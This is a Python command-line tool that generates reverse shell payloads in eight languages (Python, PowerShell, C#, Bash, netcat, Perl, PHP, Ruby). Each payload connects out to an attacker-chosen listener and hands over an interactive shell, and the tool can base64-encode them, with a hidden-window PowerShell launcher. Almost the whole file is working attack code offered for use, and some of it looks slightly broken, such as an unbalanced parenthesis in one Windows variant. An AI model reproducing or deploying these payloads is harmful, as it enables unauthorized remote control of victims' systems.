#!/usr/bin/env python3
"""
Callback — Reverse shell payload generator
Multi-platform, multi-language payloads.
"""
import sys
import os
import base64
import argparse
import textwrap


PAYLOADS = {}


def register(lang, name, aliases, payload_fn):
    PAYLOADS[lang] = {"name": name, "aliases": aliases, "fn": payload_fn}
    for a in aliases:
        PAYLOADS[a] = PAYLOADS[lang]


def payload_python(lhost, lport, shell):
    code = f'''import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{lhost}",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["{shell}","-i"])
'''
    if shell.endswith("cmd.exe"):
        code = f'''import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{lhost}",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2));subprocess.call(["{shell}","/k"])
'''
    # Fix: Windows doesn't support dup2 on sockets directly, use a different approach
    if shell.endswith("cmd.exe"):
        code = f'''import socket,subprocess as sp,os,threading
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("{lhost}",{lport}))
def r():sp.call(["{shell}"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())
threading.Thread(target=r,daemon=True).start()
try:
    while 1:
        data=os.read(s.fileno(),4096)
        if not data:break
except:pass
'''
    return code


def payload_powershell(lhost, lport, shell):
    return f'''$c=New-Object System.Net.Sockets.TCPClient("{lhost}",{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb + "# ";$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()}};$c.Close()
'''


def payload_csharp(lhost, lport, shell):
    return textwrap.dedent(f'''\
        using System;
        using System.Text;
        using System.Net.Sockets;
        using System.Diagnostics;
        using System.IO;

        namespace Callback {{
            class Shell {{
                static void Main() {{
                    using var c = new TcpClient("{lhost}", {lport});
                    using var s = c.GetStream();
                    using var p = new Process();
                    p.StartInfo.FileName = "{shell}";
                    p.StartInfo.UseShellExecute = false;
                    p.StartInfo.RedirectStandardInput = true;
                    p.StartInfo.RedirectStandardOutput = true;
                    p.StartInfo.RedirectStandardError = true;
                    p.Start();
                    var stdin = p.StandardInput;
                    var stdout = p.StandardOutput;
                    var stderr = p.StandardError;
                    var buf = new byte[8192];
                    var reader = new StreamReader(s);

                    while (true) {{
                        var line = reader.ReadLine();
                        if (line == null) break;
                        stdin.WriteLine(line);
                        while (p.StandardOutput.Peek() > -1) {{
                            var data = p.StandardOutput.Read(buf, 0, buf.Length);
                            s.Write(buf, 0, data);
                        }}
                    }}
                    p.WaitForExit();
                }}
            }}
        }}
    ''')


def payload_bash(lhost, lport, shell):
    return f'''bash -i >& /dev/tcp/{lhost}/{lport} 0>&1
'''


def payload_netcat(lhost, lport, shell):
    return f'''rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|{shell} -i 2>&1|nc {lhost} {lport} >/tmp/f
'''


def payload_perl(lhost, lport, shell):
    return f'''use Socket;$i="{lhost}";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("{shell} -i");}};
'''


def payload_php(lhost, lport, shell):
    escaped = shell.replace("\\", "\\\\\\\\").replace('"', '\\\\"')
    return f'''$s=fsockopen("{lhost}",{lport});exec("{escaped} -i <&3 >&3 2>&3");
'''


def payload_ruby(lhost, lport, shell):
    return f'''require "socket";c=TCPSocket.new("{lhost}",{lport});$stdin.reopen(c);$stdout.reopen(c);$stderr.reopen(c);$stdin.each_line{{|l|IO.popen(l,"r"){{|io|c.print io.read}}}}
'''


def init():
    register("python", "Python", ["py"], payload_python)
    register("powershell", "PowerShell", ["ps1", "ps", "pwsh"], payload_powershell)
    register("csharp", "C#", ["cs", "c#"], payload_csharp)
    register("bash", "Bash", ["sh"], payload_bash)
    register("netcat", "Netcat", ["nc"], payload_netcat)
    register("perl", "Perl", ["pl"], payload_perl)
    register("php", "PHP", ["php"], payload_php)
    register("ruby", "Ruby", ["rb"], payload_ruby)


def get_shell(lang, custom_shell=None):
    if custom_shell:
        return custom_shell
    win_langs = {"powershell", "ps1", "ps", "csharp", "cs"}
    if lang in win_langs:
        return "cmd.exe"
    return "/bin/sh"


def generate(lang, lhost, lport, shell=None):
    shell = get_shell(lang, shell)
    fn = PAYLOADS[lang]["fn"]
    return fn(lhost, lport, shell)


def main():
    init()

    parser = argparse.ArgumentParser(
        prog="callback",
        description="Reverse shell payload generator"
    )
    parser.add_argument("action", choices=["generate", "list"])
    parser.add_argument("language", nargs="?", help="Target language")
    parser.add_argument("lhost", nargs="?", help="Listener IP")
    parser.add_argument("lport", nargs="?", type=int, help="Listener port")
    parser.add_argument("-o", "--out", help="Output file")
    parser.add_argument("--shell", help="Shell path (default: cmd.exe or /bin/sh)")
    parser.add_argument("-e", "--encode", action="store_true", help="Base64 encode payload")

    args = parser.parse_args()

    if args.action == "list":
        print("Available languages:")
        seen = set()
        for key, val in PAYLOADS.items():
            if id(val) not in seen:
                seen.add(id(val))
                alias_str = ", ".join(val["aliases"])
                print(f"  {val['name']:<12} {key:<12} aliases: {alias_str}")
        return

    lang = args.language
    if lang == "all":
        if args.out:
            base_dir = args.out
            os.makedirs(base_dir, exist_ok=True)
        seen = set()
        for key, val in PAYLOADS.items():
            if id(val) not in seen:
                seen.add(id(val))
                out_path = None
                if args.out:
                    ext = key
                    out_path = os.path.join(args.out, f"callback.{ext}")
                _generate_one(key, args.lhost, args.lport, args.shell, args.encode, out_path)
        print("[+] All payloads generated")
        return

    if lang not in PAYLOADS:
        print(f"[-] Unknown language: {lang}")
        sys.exit(1)

    _generate_one(lang, args.lhost, args.lport, args.shell, args.encode, args.out)


def _generate_one(lang, lhost, lport, shell, encode, out_path):
    if not lhost or not lport:
        print("[-] lhost and lport required")
        sys.exit(1)

    code = generate(lang, lhost, lport, shell)
    ext_map = {
        "python": "py", "powershell": "ps1", "csharp": "cs",
        "bash": "sh", "netcat": "sh", "perl": "pl", "php": "php", "ruby": "rb",
    }

    if encode:
        raw = code.encode() if isinstance(code, str) else code
        code = base64.b64encode(raw).decode()
        if lang == "powershell":
            code = f"powershell -NoP -NonI -W Hidden -Enc {code}"

    if out_path:
        dir_name = os.path.dirname(out_path)
        if dir_name:
            os.makedirs(dir_name, exist_ok=True)
        with open(out_path, "w") as f:
            f.write(code)
        print(f"[+] Written: {out_path}")
    else:
        ext = ext_map.get(lang, lang)
        display = code[:500] + "..." if len(code) > 500 else code
        print(f"--- callback.{ext} ---")
        print(display)


if __name__ == "__main__":
    main()
